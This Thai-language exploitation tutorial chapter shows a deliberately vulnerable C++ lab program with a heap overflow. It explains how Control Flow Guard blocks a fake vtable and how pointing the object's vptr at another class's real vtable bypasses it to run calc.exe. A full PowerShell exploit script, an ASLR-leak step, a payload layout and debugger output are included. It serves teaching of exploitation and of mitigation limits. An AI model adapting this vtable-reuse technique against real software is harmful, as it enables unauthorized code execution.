---
title: vtable Hijacking เมื่อเปิด CFG
order: 30
draft: true
description: เปิด Control Flow Guard แล้ว vtable ปลอมใช้ไม่ได้ แต่ vtable ตัวจริงของ class อื่นยังใช้ได้
cover: /images/pwnbook/windows/cpp-objects/vtable-hijacking-with-cfg/cover.png
downloads:
  - name: win-vtable-hijacking-cfg.zip
    url: /downloads/pwnbook/windows/win-vtable-hijacking-cfg.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

# บทนำ

บทที่แล้วเราชี้ `vptr` ไปที่ `vtable` ปลอมแล้วได้ `calc.exe` มาง่าย ๆ ครับ

แต่ในบท [Windows Mitigations](/pwnbook/windows/fundamental/windows-mitigations/) เราเคยเจอ **`CFG`** (`Control Flow Guard`) ไปแล้วว่ามันเช็คปลายทางของ `call` แบบ indirect ทุกตัว และ virtual call ก็คือ `call` แบบ indirect นี่แหละ

บทนี้เราจะเอาโจทย์เดิมมา compile ด้วย `/guard:cf` แล้วดูว่า

1. ท่าเดิมตายยังไง
2. ยังเหลืออะไรให้เล่นไหม

ตอนนั้นผมทิ้ง idea ไว้ว่า "`CFG` เช็คแค่ว่าปลายทางอยู่ในรายชื่อไหม ไม่ได้เช็คว่าใช่ตัวที่ควรจะเรียกรึเปล่า" บทนี้เรามาลองทำจริงกันครับ

----
# โจทย์

```cpp title="vtc.cpp" {21,23,61,62}
// vtc.cpp
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>

char motd[0x40];                        // message of the day (ตัวแปร global)

class Pet {
public:
    virtual void speak() { puts("..."); }
    virtual void info()  { printf("note: %s\n", note); }
    char note[0x400];
};

class Dog : public Pet {
public:
    void speak() { puts("woof!"); }
};

class Robot : public Pet {              // สัตว์เลี้ยงหุ่นยนต์ : note คือคำสั่งที่จะรัน
public:
    void speak() { WinExec(note, SW_SHOW); }
};

void win() {
    puts("you win!");
    WinExec("calc.exe", SW_SHOW);
    ExitProcess(0);
}

int main(int argc, char **argv) {
    FILE *f;
    char *data, *name;
    size_t size;

    setvbuf(stdout, NULL, _IONBF, 0);
    if (argc < 2 || !(f = fopen(argv[1], "rb"))) {
        puts("usage: vtc.exe <file>");
        return 1;
    }
    data = (char *)malloc(0x1000);
    size = fread(data, 1, 0x1000, f);
    if (size < sizeof(motd)) return 1;

    memcpy(motd, data, sizeof(motd));

    if (data[0] == 'R') {               // โหมดหุ่นยนต์ (ใช้งานตามปกติ)
        Pet *bot = new Robot();
        strcpy(bot->note, "notepad.exe");
        bot->speak();
        delete bot;
        return 0;
    }

    name = (char *)malloc(0x400);
    Pet *pet = new Dog();
    strcpy(pet->note, "good boy");
    printf("motd = %p\nname = %p\npet  = %p\n", motd, name, pet);

    memcpy(name, data + sizeof(motd), size - sizeof(motd));   // Heap Overflow
    pet->speak();                       // virtual call

    delete pet;
    free(name);
    return 0;
}
```

เหมือน `vt.cpp` เกือบทุกบรรทัดครับ ที่เพิ่มมาคือ class **`Robot`** สัตว์เลี้ยงหุ่นยนต์ ที่ `speak()` ของมันคือการรันคำสั่งที่เก็บไว้ใน `note` โปรแกรมใช้ class นี้ตามปกติเมื่อไฟล์ขึ้นต้นด้วยตัว `R`

ผม compile ออกมา 2 ตัว

```bash title="x64 Native Tools Command Prompt"
cl /GS- /Od /Zi vtc.cpp /Fe:vtc.exe /link /DEBUG
cl /GS- /Od /Zi /guard:cf vtc.cpp /Fe:vtc_cfg.exe /link /GUARD:CF /DEBUG
```

รอบนี้ไม่ได้ใส่ `/DYNAMICBASE:NO` แล้วนะครับ เปิด `ASLR` ตามค่าเริ่มต้น

```text title="x64 Native Tools Command Prompt" {3,4}
C:\pwn> dumpbin /headers vtc_cfg.exe | findstr /i /c:"Dynamic base" /c:"Guard"
                   Dynamic base
                   Control Flow Guard
C:\pwn> dumpbin /loadconfig vtc_cfg.exe | findstr /c:"Guard CF function count"
                  65 Guard CF function count
```

`65` คือจำนวน function ทั้งหมดที่ `CFG` อนุญาตให้เป็นปลายทางของ indirect call ได้ครับ

# ผ่าน ASLR ก่อน

เปิด `ASLR` แล้วเราไม่รู้ address ของ `motd`, `win` หรือ `vtable` ตัวไหนเลย แต่โปรแกรมพิมพ์ address ของ `motd` ออกมาให้ทุกครั้งที่รัน และ `motd` เป็นตัวแปร global เพราะฉะนั้นแล้ว

```c
base = motd - 0x75cf0
```

และ อย่างที่เคยเห็นในบท [Windows Mitigations](/pwnbook/windows/fundamental/windows-mitigations/) base ของ `.exe` **ไม่เปลี่ยนจนกว่าจะ reboot** เราเลยรัน 2 รอบได้ รอบแรกส่งไฟล์ธรรมดาเพื่ออ่าน address รอบสองค่อยส่ง payload

| symbol | offset จาก base (ของ `vtc_cfg.exe`) |
|:---|:---|
| `win` | `0x1000` |
| `` Dog::`vftable' `` | `0x62660` |
| `` Robot::`vftable' `` | `0x62680` |
| `motd` | `0x75cf0` |

# ท่าเดิมตายยังไง

ลองท่าจากบทที่แล้วกับทั้ง 2 ตัวครับ `vtable` ปลอมใน `motd` ชี้ไปที่ `win`

```text title="PowerShell" {4,5,11}
PS C:\pwn> .\vtc_exploit.ps1 vtc.exe win
...
pet  = 0000015E7041FA90
you win!
exit code = 0x0

PS C:\pwn> .\vtc_exploit.ps1 vtc_cfg.exe win
base = 0x7ff7446a0000
motd = 00007FF744715CF0
...
exit code = 0xc0000409
```

`vtc.exe` โดนไปเรียบร้อย ส่วน `vtc_cfg.exe` เงียบ แล้วจบด้วย `0xC0000409`

มาดูว่า virtual call ของ `vtc_cfg.exe` หน้าตาเปลี่ยนไปยังไงครับ

```asm title="WinDbg : pet->speak() ใน vtc_cfg.exe" {2,3,6}
vtc_cfg!main+0x247:
    mov     rax,qword ptr [rax]                 ; rax = vptr
    mov     rax,qword ptr [rax]                 ; rax = vtable[0]  (ปลายทาง)
    mov     qword ptr [rsp+80h],rax
    mov     rcx,qword ptr [rsp+20h]             ; rcx = this
    mov     rax,qword ptr [rsp+80h]
    call    qword ptr [vtc_cfg!__guard_dispatch_icall_fptr]
```

2 บรรทัดแรกยังเหมือนเดิม อ่าน `vptr` แล้วอ่านช่องที่ 0 แต่แทนที่จะ `call` ไปเลย มันส่งปลายทาง (ใน `rax`) ไปให้ `__guard_dispatch_icall` ตรวจก่อน

```text title="WinDbg (ส่ง payload ท่าเดิม)" {1,3}
(944.12d0): Security check failure or stack buffer overrun - code c0000409 (!!! second chance !!!)
ntdll!...:
00007fff`61225270 cd29            int     29h
```

`int 29h` คือ `__fastfail` ครับ Windows ปิดโปรแกรมทิ้งทันทีโดยไม่ให้โอกาส exception handler ตัวไหนได้ทำงานเลย

สังเกตนะครับว่า `CFG` **ไม่ได้สนใจว่า `vptr` ชี้ไปที่ไหน** `vptr` ของเราชี้ไปที่ `motd` ซึ่งไม่ใช่ `vtable` จริงแน่ ๆ แต่มันก็ยอมอ่าน สิ่งที่มันตรวจคือ **ค่าที่อ่านออกมาได้** ว่าเป็นต้น function ที่อยู่ในรายชื่อไหม และ `win` ไม่อยู่ เพราะไม่เคยมีใครเอา address ของมันไปใช้

# แล้วอะไรอยู่ในรายชื่อบ้าง

virtual function ทุกตัวครับ เพราะ address ของมันถูกเขียนไว้ใน `vtable` และ ในนั้นมีตัวหนึ่งที่น่าสนใจมาก

```cpp
class Robot : public Pet {
public:
    void speak() { WinExec(note, SW_SHOW); }
};
```

`Robot::speak` เป็นปลายทางที่ **ถูกต้องตามกฎของ `CFG`** และ มันรันคำสั่งจาก `this->note`

จำจากบทที่แล้วได้ไหมครับ ตอน virtual call `rcx` คือ `this` คือ object `pet` ของเรา และ `note` ของมันอยู่ถัดจาก `vptr` พอดี ซึ่ง overflow ของเราเขียนถึง

เพราะฉะนั้นแล้วเราไม่ต้องสร้าง `vtable` ปลอมเลยครับ แค่ **เปลี่ยน `vptr` ของหมาให้ชี้ไปที่ `vtable` ตัวจริงของ `Robot`** แล้วเขียนคำสั่งที่อยากรันลงใน `note`

```memory
id: vt-reuse
title: เปลี่ยนหมาให้เป็นหุ่นยนต์
caption: object `pet` เป็น `Dog` : `vptr` ชี้ไปที่ `vtable` ของ `Dog` และ `note` คือ `"good boy"`
[object pet (Heap)]
vptr | base + 0x62660 | Dog::`vftable'
note | "good boy" |
[vtable ของ Dog (.rdata)]
Dog ช่อง 0 | Dog::speak | puts("woof!")
[vtable ของ Robot (.rdata)]
Robot ช่อง 0 | Robot::speak | WinExec(note)
--- overflow ทับ `vptr` ด้วย address ของ `vtable` ตัวจริงของ `Robot` (ห่างจากของ `Dog` แค่ `0x20`)
vptr = base + 0x62680 | Robot::`vftable' #red
--- เขียนต่ออีกนิด ทับ `note` ด้วยคำสั่งของเรา
note = "calc.exe" #red
--- `pet->speak()` : อ่านช่องที่ 0 ได้ `Robot::speak` `CFG` ตรวจแล้วอยู่ในรายชื่อ ปล่อยผ่าน
Robot ช่อง 0 #green
--- `Robot::speak` ทำงานกับ `this` ซึ่งคือ `pet` ของเรา เลยรัน `WinExec("calc.exe")`
note #green
```

# Exploit

```powershell title="exploit.ps1"
param($exe = "vtc_cfg.exe", $mode = "robot")
function p64([Int64]$v) { [BitConverter]::GetBytes($v) }
function ascii($s) { [Text.Encoding]::ASCII.GetBytes($s) }

# [1] รอบแรก: ส่งไฟล์ธรรมดา แล้วอ่าน address ของ motd -> ได้ base ของ .exe
[IO.File]::WriteAllBytes("C:\pwn\vtc_ok.bin", [byte[]](,0x00 * 0x40 + (ascii "Nate")))
$out  = (& C:\pwn\$exe C:\pwn\vtc_ok.bin)[0]            # "motd = 00007FF6..."
$motd = [Convert]::ToInt64($out.Split("=")[1].Trim(), 16)
$base = $motd - 0x75cf0
"base = 0x{0:x}" -f $base

if ($mode -eq "win") {
    # [2a] vtable ปลอมใน motd ที่ชี้ไป win (ท่าจากบทที่แล้ว)
    $payload  = (p64 ($base + 0x1000)) * 2 + [byte[]](,0x00 * 0x30)
    $payload += [byte[]](,0x41 * 0x400) + [byte[]](,0x42 * 0x10)
    $payload += p64 $motd                               # vptr = motd
} else {
    # [2b] ใช้ vtable จริงของ Robot และ ใส่คำสั่งลงใน note
    $payload  = [byte[]](,0x00 * 0x40)
    $payload += [byte[]](,0x41 * 0x400) + [byte[]](,0x42 * 0x10)
    $payload += p64 ($base + 0x62680)                   # vptr = Robot::`vftable'
    $payload += ascii "calc.exe"                        # note
    $payload += [byte]0
}
[IO.File]::WriteAllBytes("C:\pwn\vtc.bin", [byte[]]$payload)
& C:\pwn\$exe C:\pwn\vtc.bin
"exit code = 0x{0:x}" -f $LASTEXITCODE
```

```payload title="vtc.bin (โหมด robot)"
mark: 0x40 = จบ motd
mark: 0x450 = vptr
mark: 0x458 = note
"\x00" * 0x40 | `motd` (ไม่ได้ใช้แล้ว) #dim
"A" * 0x400 | เต็ม chunk `name` #dim
"B" * 0x10 | header ของ `pet` (พัง) #gold
p64(base + 0x62680) | `vptr` = `` Robot::`vftable' `` #red
"calc.exe\x00" | `note` #red
```

![calc](/images/pwnbook/windows/cpp-objects/vtable-hijacking-with-cfg/cfg-calc.png "ท่าเดิมโดน CFG ปิดทิ้ง แต่ยืม vtable ของ Robot แล้วผ่าน")

รอบแรก (`win`) จบด้วย `0xc0000409` ไม่มีอะไรเกิดขึ้น รอบสอง (`robot`) `calc.exe` เด้งขึ้นมาครับ! ทั้งที่เป็น `.exe` ตัวเดียวกันที่เปิด `CFG` อยู่ ผมรันซ้ำ 5 รอบได้ `calc.exe` ทั้ง 5 รอบ

> [!NOTE]
> รอบที่สำเร็จจบด้วย `0xc0000374` (`STATUS_HEAP_CORRUPTION`) นะครับ เพราะ `Robot::speak` return กลับมาที่ `main` ตามปกติ แล้ว `delete pet` ก็ไปเจอ header ที่เราทับพังไว้ เหมือนที่เคยเจอในบท Heap Overflow แต่ตอนนั้น `calc.exe` ถูกเปิดไปแล้ว

# CFG กันอะไรได้จริง ๆ

| ท่า | `CFG` |
|:---|:---|
| `vtable` ปลอมที่ชี้ไป function ที่ไม่เคยถูกเอา address ไปใช้ (`win`) | กันได้ |
| `vtable` ปลอมที่ชี้ไปกลาง function (gadget ของ `ROP`, `Stack Pivot`) | กันได้ เพราะไม่ใช่ต้น function |
| `vtable` ปลอมที่ชี้ไป shellcode | กันได้ |
| `vptr` ชี้ไป `vtable` ตัวจริงของ class อื่น | **กันไม่ได้** |
| `vtable` ปลอมที่ชี้ไปต้น function ที่อยู่ในรายชื่อ (เช่น virtual function ของ class อื่น) | **กันไม่ได้** |

> [!NOTE]
> ในบทนี้ผมทดลองแค่แถวที่ 1 และ แถวที่ 4 นะครับ แถวอื่นมาจากหลักการทำงานของ `CFG` ที่ตรวจว่าปลายทางเป็นต้น function ในรายชื่อหรือเปล่า

ท่าที่เราใช้ในบทนี้มีชื่อเรียกหลายแบบครับ เช่น **`vtable reuse`** หรือ ถ้าต่อ virtual function หลาย ๆ ตัวเข้าด้วยกันก็เรียกว่า **`COOP`** (`Counterfeit Object-Oriented Programming`) หลักการเดียวกับ `ROP` เลย คือ **ใช้โค้ดที่มีอยู่แล้ว** แค่เปลี่ยนจาก gadget เป็น function ทั้งตัว

> 🤔 "โจทย์นี้มี `Robot` ที่รันคำสั่งให้เลย ของจริงจะมีเหรอ ?"

ตรง ๆ เลยครับ class แบบ `Robot` ผมตั้งใจใส่มาให้เห็นภาพ โปรแกรมจริงไม่ได้ใจดีขนาดนี้ แต่โปรแกรมจริงก็ใหญ่กว่านี้มาก มี virtual function เป็นหมื่นตัว (บวกกับของทุก DLL ที่โหลดมา) งานของคนเขียน exploit คือไล่หาตัวที่ทำสิ่งที่เป็นประโยชน์กับ `this` ที่เราคุมได้ เช่น เขียนค่าจาก field หนึ่งลงไปที่ pointer ใน field อีกตัว ซึ่งให้ Arbitrary Write

> [!NOTE]
> มี `CFI` แบบที่ละเอียดกว่านี้ครับ เช่น `-fsanitize=cfi-vcall` ของ `clang` ที่เช็คด้วยว่า `vtable` เป็นของ class ที่ถูกต้องหรือเปล่า ผมไม่ได้ทดลองนะครับ แต่สังเกตว่า `Robot` ของเราก็เป็นลูกของ `Pet` เหมือนกับ `Dog` เพราะฉะนั้นแล้วการเช็คแค่ว่า "เป็น `Pet` ไหม" ก็ยังไม่พอสำหรับโจทย์นี้

# สรุป

- `/guard:cf` เปลี่ยน virtual call จาก `call [rax]` เป็นการส่งปลายทางให้ `__guard_dispatch_icall` ตรวจก่อน ถ้าไม่ผ่านโดน `__fastfail` (`0xC0000409`)
- `CFG` ตรวจ **ปลายทาง** ว่าเป็นต้น function ที่อยู่ในรายชื่อไหม ไม่ได้ตรวจว่า `vptr` ชี้ไปที่ `vtable` จริงหรือเปล่า และ ไม่ได้ตรวจว่าเป็น function ที่ควรถูกเรียกตรงนั้นไหม
- virtual function ทุกตัวอยู่ในรายชื่อ เราเลยชี้ `vptr` ไปที่ `vtable` ตัวจริงของ class อื่นได้
- `rcx` (`this`) ยังชี้ไปที่ object ที่เราคุมข้อมูล function ที่ยืมมาเลยทำงานกับข้อมูลของเรา
- mitigation ไม่ได้ลบบัคทิ้ง มันแค่ทำให้ตัวเลือกของเราน้อยลง

ประมาณนี้ครับ!
